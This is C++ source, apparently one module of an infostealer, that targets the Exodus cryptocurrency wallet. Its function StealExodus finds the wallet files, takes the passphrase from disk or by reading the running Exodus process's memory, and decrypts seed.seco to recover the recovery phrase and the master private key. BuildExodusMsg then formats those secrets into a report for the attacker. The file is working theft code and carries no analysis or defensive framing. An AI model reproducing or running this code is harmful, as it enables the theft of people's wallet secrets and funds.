"mosquito","mother","motion","motor","mountain","mouse","move","movie",
"much","muffin","mule","multiply","muscle","museum","mushroom","music",
"must","mutual","myself","mystery","myth","naive","name","napkin",
"narrow","nasty","nation","nature","near","neck","need","negative",
"neglect","neither","nephew","nerve","nest","net","network","neutral",
"never","news","next","nice","night","noble","noise","nominee",
"noodle","normal","north","nose","notable","note","nothing","notice",
"novel","now","nuclear","number","nurse","nut","oak","obey",
"object","oblige","obscure","observe","obtain","obvious","occur","ocean",
"october","odor","off","offer","office","often","oil","okay",
"old","olive","olympic","omit","once","one","onion","online",
"only","open","opera","opinion","oppose","option","orange","orbit",
"orchard","order","ordinary","organ","orient","original","orphan","ostrich",
"other","outdoor","outer","output","outside","oval","oven","over",
"own","owner","oxygen","oyster","ozone","pact","paddle","page",
"pair","palace","palm","panda","panel","panic","panther","paper",
"parade","parent","park","parrot","party","pass","patch","path",
"patient","patrol","pattern","pause","pave","payment","peace","peanut",
"pear","peasant","pelican","pen","penalty","pencil","people","pepper",
"perfect","permit","person","pet","phone","photo","phrase","physical",
"piano","picnic","picture","piece","pig","pigeon","pill","pilot",
"pink","pioneer","pipe","pistol","pitch","pizza","place","planet",
"plastic","plate","play","please","pledge","pluck","plug","plunge",
"poem","poet","point","polar","pole","police","pond","pony",
"pool","popular","portion","position","possible","post","potato","pottery",
"poverty","powder","power","practice","praise","predict","prefer","prepare",
"present","pretty","prevent","price","pride","primary","print","priority",
"prison","private","prize","problem","process","produce","profit","program",
"project","promote","proof","property","prosper","protect","proud","provide",
"public","pudding","pull","pulp","pulse","pumpkin","punch","pupil",
"puppy","purchase","purity","purpose","purse","push","put","puzzle",
"pyramid","quality","quantum","quarter","question","quick","quit","quiz",
"quote","rabbit","raccoon","race","rack","radar","radio","rail",
"rain","raise","rally","ramp","ranch","random","range","rapid",
"rare","rate","rather","raven","raw","razor","ready","real",
"reason","rebel","rebuild","recall","receive","recipe","record","recycle",
"reduce","reflect","reform","refuse","region","regret","regular","reject",
"relax","release","relief","rely","remain","remember","remind","remove",
"render","renew","rent","reopen","repair","repeat","replace","report",
"require","rescue","resemble","resist","resource","response","result","retire",
"retreat","return","reunion","reveal","review","reward","rhythm","rib",
"ribbon","rice","rich","ride","ridge","rifle","right","rigid",
"ring","riot","ripple","risk","ritual","rival","river","road",
"roast","robot","robust","rocket","romance","roof","rookie","room",
"rose","rotate","rough","round","route","royal","rubber","rude",
"rug","rule","run","runway","rural","sad","saddle","sadness",
"safe","sail","salad","salmon","salon","salt","salute","same",
"sample","sand","satisfy","satoshi","sauce","sausage","save","say",
"scale","scan","scare","scatter","scene","scheme","school","science",
"scissors","scorpion","scout","scrap","screen","script","scrub","sea",
"search","season","seat","second","secret","section","security","seed",
"seek","segment","select","sell","seminar","senior","sense","sentence",
"series","service","session","settle","setup","seven","shadow","shaft",
"shallow","share","shed","shell","sheriff","shield","shift","shine",
"ship","shiver","shock","shoe","shoot","shop","short","shoulder",
"shove","shrimp","shrug","shuffle","shy","sibling","sick","side",
"siege","sight","sign","silent","silk","silly","silver","similar",
"simple","since","sing","siren","sister","situate","six","size",
"skate","sketch","ski","skill","skin","skirt","skull","slab",
"slam","sleep","slender","slice","slide","slight","slim","slogan",
"slot","slow","slush","small","smart","smile","smoke","smooth",
"snack","snake","snap","sniff","snow","soap","soccer","social",
"sock","soda","soft","solar","soldier","solid","solution","solve",
"someone","song","soon","sorry","sort","soul","sound","soup",
"source","south","space","spare","spatial","spawn","speak","special",
"speed","spell","spend","sphere","spice","spider","spike","spin",
"spirit","split","spoil","sponsor","spoon","sport","spot","spray",
"spread","spring","spy","square","squeeze","squirrel","stable","stadium",
"staff","stage","stairs","stamp","stand","start","state","stay",
"steak","steel","stem","step","stereo","stick","still","sting",
"stock","stomach","stone","stool","story","stove","strategy","street",
"strike","strong","struggle","student","stuff","stumble","style","subject",
"submit","subway","success","such","sudden","suffer","sugar","suggest",
"suit","summer","sun","sunny","sunset","super","supply","supreme",
"sure","surface","surge","surprise","surround","survey","suspect","sustain",
"swallow","swamp","swap","swarm","swear","sweet","swift","swim",
"swing","switch","sword","symbol","symptom","syrup","system","table",
"tackle","tag","tail","talent","talk","tank","tape","target",
"task","taste","tattoo","taxi","teach","team","tell","ten",
"tenant","tennis","tent","term","test","text","thank","that",
"theme","then","theory","there","they","thing","this","thought",
"three","thrive","throw","thumb","thunder","ticket","tide","tiger",
"tilt","timber","time","tiny","tip","tired","tissue","title",
"toast","tobacco","today","toddler","toe","together","toilet","token",
"tomato","tomorrow","tone","tongue","tonight","tool","tooth","top",
"topic","topple","torch","tornado","tortoise","toss","total","tourist",
"toward","tower","town","toy","track","trade","traffic","tragic",
"train","transfer","trap","trash","travel","tray","treat","tree",
"trend","trial","tribe","trick","trigger","trim","trip","trophy",
"trouble","truck","true","truly","trumpet","trust","truth","try",
"tube","tuition","tumble","tuna","tunnel","turkey","turn","turtle",
"twelve","twenty","twice","twin","twist","two","type","typical",
"ugly","umbrella","unable","unaware","uncle","uncover","under","undo",
"unfair","unfold","unhappy","uniform","unique","unit","universe","unknown",
"unlock","until","unusual","unveil","update","upgrade","uphold","upon",
"upper","upset","urban","urge","usage","use","used","useful",
"useless","usual","utility","vacant","vacuum","vague","valid","valley",
"valve","van","vanish","vapor","various","vast","vault","vehicle",
"velvet","vendor","venture","venue","verb","verify","version","very",
"vessel","veteran","viable","vibrant","vicious","victory","video","view",
"village","vintage","violin","virtual","virus","visa","visit","visual",
"vital","vivid","vocal","voice","void","volcano","volume","vote",
"voyage","wage","wagon","wait","walk","wall","walnut","want",
"warfare","warm","warrior","wash","wasp","waste","water","wave",
"way","wealth","weapon","wear","weasel","weather","web","wedding",
"weekend","weird","welcome","west","wet","whale","what","wheat",
"wheel","when","where","whip","whisper","wide","width","wife",
"wild","will","win","window","wine","wing","wink","winner",
"winter","wire","wisdom","wise","wish","witness","wolf","woman",
"wonder","wood","wool","word","work","world","worry","worth",
"wrap","wreck","wrestle","wrist","write","wrong","yard","year",
"yellow","you","young","youth","zebra","zero","zone","zoo"
};
static const size_t kBip39Count = sizeof(kBip39) / sizeof(kBip39[0]);

static std::string XMnemonic(const std::vector<uint8_t>& entropy) {
    size_t eb = entropy.size();
    if (eb != 16 && eb != 20 && eb != 24 && eb != 28 && eb != 32) return {};
    if (kBip39Count != 2048) return {};
    XSha256 h;
    h.update(entropy.data(), entropy.size());
    uint8_t dg[32];
    h.final(dg);
    int cb = (int)eb * 8 / 32;
    int words = (int)(eb * 8 + cb) / 11;
    std::string o;
    for (int i = 0; i < words; i++) {
        uint32_t idx = 0;
        for (int b = 0; b < 11; b++) {
            int bit = i * 11 + b;
            int v;
            if (bit < (int)eb * 8) v = (entropy[bit / 8] >> (7 - (bit % 8))) & 1;
            else v = (dg[0] >> (7 - (bit - (int)eb * 8))) & 1;
            idx = (idx << 1) | (uint32_t)v;
        }
        if (idx >= 2048) return {};
        if (i) o += ' ';
        o += kBip39[idx];
    }
    return o;
}

// ================= SECO =================
struct XSeco {
    std::vector<uint8_t> header, checksum, meta, blob;
};
struct XMeta {
    uint32_t n = 0, r = 0, p = 0;
    std::vector<uint8_t> salt;
    std::vector<uint8_t> bkIv, bkTag, encKey;
    std::vector<uint8_t> blobIv, blobTag;
};
static bool XParseSeco(const std::vector<uint8_t>& d, XSeco& o) {
    o = XSeco();
    if (d.size() < 224 + 32 + 256 + 4) return false;
    o.header.assign(d.begin(), d.begin() + 224);
    o.checksum.assign(d.begin() + 224, d.begin() + 256);
    o.meta.assign(d.begin() + 256, d.begin() + 512);
    uint32_t bl = XBe32(&d[512]);
    if (bl > 64 * 1024 * 1024) return false;
    if (d.size() < 516 + bl) return false;
    o.blob.assign(d.begin() + 516, d.begin() + 516 + bl);
    return true;
}
static bool XMetaOf(const XSeco& s, XMeta& m) {
    m = XMeta();
    if (s.meta.size() < 256) return false;
    const uint8_t* p = s.meta.data();
    m.salt.assign(p, p + 32);
    m.n = XBe32(p + 32); m.r = XBe32(p + 36); m.p = XBe32(p + 40);
    if (m.n != 16384 || m.r != 8 || m.p != 1) return false;
    m.bkIv.assign(p + 76, p + 88);
    m.bkTag.assign(p + 88, p + 104);
    m.encKey.assign(p + 104, p + 136);
    m.blobIv.assign(p + 136, p + 148);
    m.blobTag.assign(p + 148, p + 164);
    return true;
}

// ================= passphrase: disco, backups, memoria =================
static std::string XPassJson(const std::string& f) {
    std::ifstream in(f, std::ios::binary);
    if (!in) return {};
    std::string b((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    if (b.empty() || b.size() > 65536) return {};
    J root;
    if (!JParse(b, root)) return {};
    const J* v = JGet(root, "passphrase");
    if (v && v->t == 4 && !v->s.empty() && v->s.size() < 1024) return v->s;
    return {};
}
static std::string XPassDisk(const std::string& appdata) {
    std::string p = XPassJson(appdata + "\\Exodus\\exodus.wallet\\passphrase.json");
    if (!p.empty()) return p;
    std::string br = appdata + "\\Exodus\\backups\\wallet";
    if (!XIsDir(br)) return {};
    std::vector<std::string> dirs;
    std::error_code ec;
    fs::directory_iterator it(br, ec);
    if (!ec) for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        dirs.push_back(e.path().string());
    }
    std::sort(dirs.rbegin(), dirs.rend());
    for (auto& d : dirs) {
        std::string q = XPassJson(d + "\\exodus.wallet\\passphrase.json");
        if (!q.empty()) return q;
    }
    return {};
}
static DWORD XExodusPid() {
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe;
    pe.dwSize = sizeof(pe);
    DWORD out = 0;
    if (Process32FirstW(s, &pe)) do {
        if (_wcsicmp(pe.szExeFile, L"Exodus.exe") == 0) { out = pe.th32ProcessID; break; }
    } while (Process32NextW(s, &pe));
    CloseHandle(s);
    return out;
}
static std::string XUrlDec(const std::string& s) {
    std::string o;
    for (size_t i = 0; i < s.size(); i++) {
        if (s[i] == '%' && i + 2 < s.size() &&
            isxdigit((unsigned char)s[i+1]) && isxdigit((unsigned char)s[i+2])) {
            char hb[3] = { s[i+1], s[i+2], 0 };
            o += (char)strtoul(hb, nullptr, 16);
            i += 2;
        } else if (s[i] == '+') {
            o += ' ';
        } else {
            o += s[i];
        }
    }
    return o;
}
static std::string XPassMem() {
    // un solo intento, acotado (sin loops infinitos): fail-open si no esta
    DWORD pid = XExodusPid();
    if (!pid) return {};
    HANDLE h = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, pid);
    if (!h) return {};
    std::string found;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    uintptr_t cur = 0;
    uintptr_t maxA = (uintptr_t)si.lpMaximumApplicationAddress;
    const std::string tgt = "#%7B%22passphrase%22%3A%22";
    uint64_t budget = 256 * 1024 * 1024;
    DWORD regions = 0;
    while (cur < maxA && budget && regions < 65536) {
        MEMORY_BASIC_INFORMATION mbi;
        if (VirtualQueryEx(h, (LPCVOID)cur, &mbi, sizeof(mbi)) != sizeof(mbi)) break;
        if (mbi.RegionSize == 0) break;
        if (mbi.State == MEM_COMMIT && mbi.Protect == PAGE_READWRITE) {
            SIZE_T rd = mbi.RegionSize;
            if ((uint64_t)rd > budget) rd = (SIZE_T)budget;
            if (rd > 0 && rd <= 64 * 1024 * 1024) {
                std::vector<char> buf;
                try { buf.resize(rd); } catch (...) { break; }
                SIZE_T got = 0;
                if (ReadProcessMemory(h, mbi.BaseAddress, buf.data(), rd, &got) && got > tgt.size()) {
                    std::string_view sv(buf.data(), got);
                    size_t f = sv.find(tgt);
                    if (f != std::string::npos) {
                        size_t s = f + tgt.size();
                        size_t e = sv.find("%22", s);
                        if (e != std::string::npos && e - s < 1024 && e > s) {
                            found = XUrlDec(std::string(sv.substr(s, e - s)));
                            if (!found.empty()) break;
                        }
                    }
                }
            }
            budget -= rd;
        }
        cur += mbi.RegionSize;
        regions++;
    }
    CloseHandle(h);
    return found;
}
static std::string XExodusVersion(const std::string& local) {
    std::string base = local + "\\Exodus";
    if (!XIsDir(base)) return {};
    std::error_code ec;
    fs::directory_iterator it(base, ec);
    if (ec) return {};
    std::string best;
    for (auto& e : it) {
        std::error_code ec2;
        if (!e.is_directory(ec2) || ec2) continue;
        std::string n;
        try { n = e.path().filename().string(); } catch (...) { continue; }
        if (n.rfind("app-", 0) == 0 && n.size() > 4 && n > best) best = n.substr(4);
    }
    return best;
}

// ================= unsafe-storage report (minijson) =================
static std::string XStorageReport(const std::string& js) {
    J root;
    if (!JParse(js, root) || root.t != 6) return {};
    std::string r;
    const J* au = JGet(root, "!analytics!userId");
    if (au && au->t == 4 && !au->s.empty()) r += "UserID: " + au->s + "\n";
    const J* an = JGet(root, "!analytics!anonymousId");
    if (an && an->t == 4 && !an->s.empty()) r += "AnonID: " + an->s + "\n";
    std::set<std::string> cur;
    const std::string kPre = "!marketHistory!prices-USD-";
    for (auto& kv : root.o) {
        if (kv.first.rfind(kPre, 0) == 0) {
            std::string a = kv.first.substr(kPre.size());
            if (a.size() > 4 && a.compare(a.size() - 4, 4, "-day") == 0) a.resize(a.size() - 4);
            else if (a.size() > 5 && a.compare(a.size() - 5, 5, "-hour") == 0) a.resize(a.size() - 5);
            else if (a.size() > 7 && a.compare(a.size() - 7, 7, "-minute") == 0) a.resize(a.size() - 7);
            if (!a.empty()) cur.insert(a);
        }
    }
    const J* w = JGet(root, "wallets");
    if (w && w->t == 6) for (auto& kv : w->o) cur.insert(kv.first);
    r += "Currencies(" + std::to_string(cur.size()) + "):";
    int n = 0;
    for (auto& c : cur) {
        if (n >= 60) { r += " ...+" + std::to_string(cur.size() - n); break; }
        r += (n ? "," : " ") + c;
        n++;
    }
    r += "\n";
    const J* wa = JGet(root, "!walletAccounts!");
    if (wa && wa->t == 6) {
        const J* act = JGet(*wa, "activeWalletAccount");
        if (act && act->t == 4) r += "Active: " + act->s + "\n";
        int ac = 0;
        for (auto& kv : wa->o) {
            if (kv.first == "activeWalletAccount" || kv.second.t != 6) continue;
            if (ac >= 16) break;
            r += "Acc " + kv.first;
            const J* nm = JGet(kv.second, "name");
            const J* tp = JGet(kv.second, "type");
            if (nm && nm->t == 4) r += " name=" + nm->s;
            if (tp && tp->t == 4) r += " type=" + tp->s;
            r += "\n";
            ac++;
        }
    }
    return r;
}

// ================= entry =================
ExodusOut StealExodus() {
    ExodusOut o;
    try {
        std::string appdata = XEnv(L"APPDATA");
        if (appdata.empty()) {
            o.summary = "Exodus: n/a";
            return o;
        }
        std::string seedP = appdata + "\\Exodus\\exodus.wallet\\seed.seco";
        if (!XHasFile(seedP)) {
            o.summary = "Exodus: not installed";
            return o;
        }
        o.found = true;
        o.version = XExodusVersion(XEnv(L"LOCALAPPDATA"));

        std::string pass = XPassDisk(appdata);
        if (pass.empty()) pass = XPassMem();
        if (pass.empty()) {
            o.summary = std::string("Exodus: locked (no passphrase)") +
                        (o.version.empty() ? "" : " v" + o.version);
            return o;
        }

        std::vector<uint8_t> fd;
        if (!XRead(seedP, fd, 8 * 1024 * 1024) || fd.empty()) {
            o.summary = "Exodus: locked (unreadable seed)";
            return o;
        }
        XSeco seco;
        XMeta meta;
        if (!XParseSeco(fd, seco) || !XMetaOf(seco, meta)) {
            o.summary = "Exodus: locked (bad seco)";
            return o;
        }
        uint8_t dkRaw[32];
        if (!XScrypt((const uint8_t*)pass.data(), pass.size(),
                     meta.salt.data(), meta.salt.size(),
                     meta.n, meta.r, meta.p, dkRaw, 32)) {
            o.summary = "Exodus: locked (scrypt fail)";
            return o;
        }
        std::vector<uint8_t> dk(dkRaw, dkRaw + 32);
        std::vector<uint8_t> blobKey;
        if (!XAesGcmRaw(dk, meta.bkIv.data(), meta.bkIv.size(),
                        meta.bkTag.data(), meta.bkTag.size(),
                        meta.encKey.data(), meta.encKey.size(), blobKey) || blobKey.size() != 32) {
            o.summary = "Exodus: locked (wrong passphrase)";
            return o;
        }
        std::vector<uint8_t> comp;
        if (!XAesGcmRaw(blobKey, meta.blobIv.data(), meta.blobIv.size(),
                        meta.blobTag.data(), meta.blobTag.size(),
                        seco.blob.data(), seco.blob.size(), comp) || comp.empty()) {
            o.summary = "Exodus: locked (blob decrypt fail)";
            return o;
        }
        { wchar_t dd[2] = {0};
          if (GetEnvironmentVariableW(L"EXO_DBG", dd, 2) > 0) {
              printf("[dbg] comp-size=%u magic=%02X%02X%02X%02X\n",
                     (unsigned)comp.size(),
                     comp.size() > 0 ? comp[0] : 0, comp.size() > 1 ? comp[1] : 0,
                     comp.size() > 2 ? comp[2] : 0, comp.size() > 3 ? comp[3] : 0);
              int gpos = -1;
              for (size_t i = 0; i + 1 < comp.size(); i++)
                  if (comp[i] == 0x1f && comp[i+1] == 0x8b) { gpos = (int)i; break; }
              printf("[dbg] gzip-magic-at=%d\n", gpos);
              if (comp.size() > 8) {
                  std::vector<uint8_t> t(comp.begin() + 4, comp.end());
                  std::vector<uint8_t> o2;
                  bool ok2 = XGunzip(t, o2);
                  printf("[dbg] gunzip-at4=%d out=%u\n", ok2 ? 1 : 0, (unsigned)o2.size());
                  size_t p = 0;
                  for (int ci = 0; ci < 8 && p + 4 <= comp.size(); ci++) {
                      uint32_t L = XBe32(&comp[p]);
                      printf("[dbg] chunk%d off=%u len=%u\n", ci, (unsigned)p, L);
                      if (L == 0 || L > comp.size() - p - 4) break;
                      std::vector<uint8_t> seg(comp.begin() + p + 4, comp.begin() + p + 4 + L);
                      std::vector<uint8_t> o3, o4;
                      bool ok3 = XGunzip(seg, o3);
                      bool ok4 = XInflate(seg.data(), seg.size(), o4);
                      printf("[dbg] chunk%d gunzip=%d(%u) raw=%d(%u)\n", ci,
                             ok3 ? 1 : 0, (unsigned)o3.size(), ok4 ? 1 : 0, (unsigned)o4.size());
                      p += 4 + L;
                  }
              }
          } }
        std::vector<uint8_t> plain;
        if (!XGunzipFramed(comp, plain) || plain.size() < 64 + 16) {
            o.summary = "Exodus: locked (inflate fail)";
            return o;
        }
        std::vector<uint8_t> masterSeed(plain.begin(), plain.begin() + 64);
        std::vector<uint8_t> entropy(plain.begin() + 64, plain.end());
        std::string mn = XMnemonic(entropy);
        if (mn.empty()) {
            o.summary = "Exodus: locked (bad entropy)";
            return o;
        }
        o.mnemonic = mn;
        o.masterHex = XHex(masterSeed.data(), masterSeed.size());
        // BIP32 master: HMAC-SHA512("Bitcoin seed", seed)
        static const uint8_t kBtc[] = {'B','i','t','c','o','i','n',' ','s','e','e','d'};
        std::vector<uint8_t> I = XHmacSha512(kBtc, sizeof(kBtc), masterSeed.data(), masterSeed.size());
        if (I.size() != 64) {
            o.summary = "Exodus: locked (bip32 fail)";
            return o;
        }
        o.privHex = XHex(I.data(), 32);
        o.chainHex = XHex(I.data() + 32, 32);

        // unsafe-storage (best effort, nunca tumba el unlock)
        std::string usP = appdata + "\\Exodus\\exodus.wallet\\unsafe-storage.json";
        std::vector<uint8_t> ud;
        if (XRead(usP, ud, 32 * 1024 * 1024) && !ud.empty()) {
            std::string js;
            if (!ud.empty() && ud[0] == '{') {
                js.assign(ud.begin(), ud.end());
            } else {
                XSeco us;
                if (XParseSeco(ud, us) && us.meta.size() >= 164) {
                    const uint8_t* m = us.meta.data();
                    std::vector<uint8_t> cc;
                    if (XAesGcmRaw(dk, m + 136, 12, m + 148, 16,
                                   us.blob.data(), us.blob.size(), cc) && !cc.empty()) {
                        std::vector<uint8_t> jd;
                        if (XGunzipFramed(cc, jd) && !jd.empty()) js.assign(jd.begin(), jd.end());
                    }
                }
            }
            if (!js.empty()) o.report = XStorageReport(js);
        }

        o.unlocked = true;
        size_t words = 1;
        for (char ch : mn) if (ch == ' ') words++;
        o.summary = std::string("Exodus: UNLOCKED ") + std::to_string(words) + "w" +
                    (o.version.empty() ? "" : (" v" + o.version));
    } catch (...) {
        if (!o.unlocked) o.summary = "Exodus: error";
    }
    return o;
}

std::string BuildExodusMsg(const ExodusOut& e) {
    std::string r = "\xF0\x9F\xAA\x99 Exodus \xF0\x9F\xAA\x99\n";
    if (!e.found) { r += "  \xE2\x80\xA2 not installed"; return r; }
    if (!e.unlocked) { r += "  \xE2\x80\xA2 " + e.summary; return r; }
    r += "  \xE2\x80\xA2 " + e.summary + "\n";
    r += "  \xE2\x80\xA2 mnemonic: " + e.mnemonic + "\n";
    r += "  \xE2\x80\xA2 master: 0x" + e.masterHex + "\n";
    r += "  \xE2\x80\xA2 priv: 0x" + e.privHex + "\n";
    r += "  \xE2\x80\xA2 chain: 0x" + e.chainHex + "\n";
    if (!e.report.empty()) {
        std::string rep = e.report;
        if (rep.size() > 1500) { rep.resize(1500); rep += "\n...[truncated]"; }
        r += "  \xE2\x80\xA2 " + rep;
    }
    return r;
}
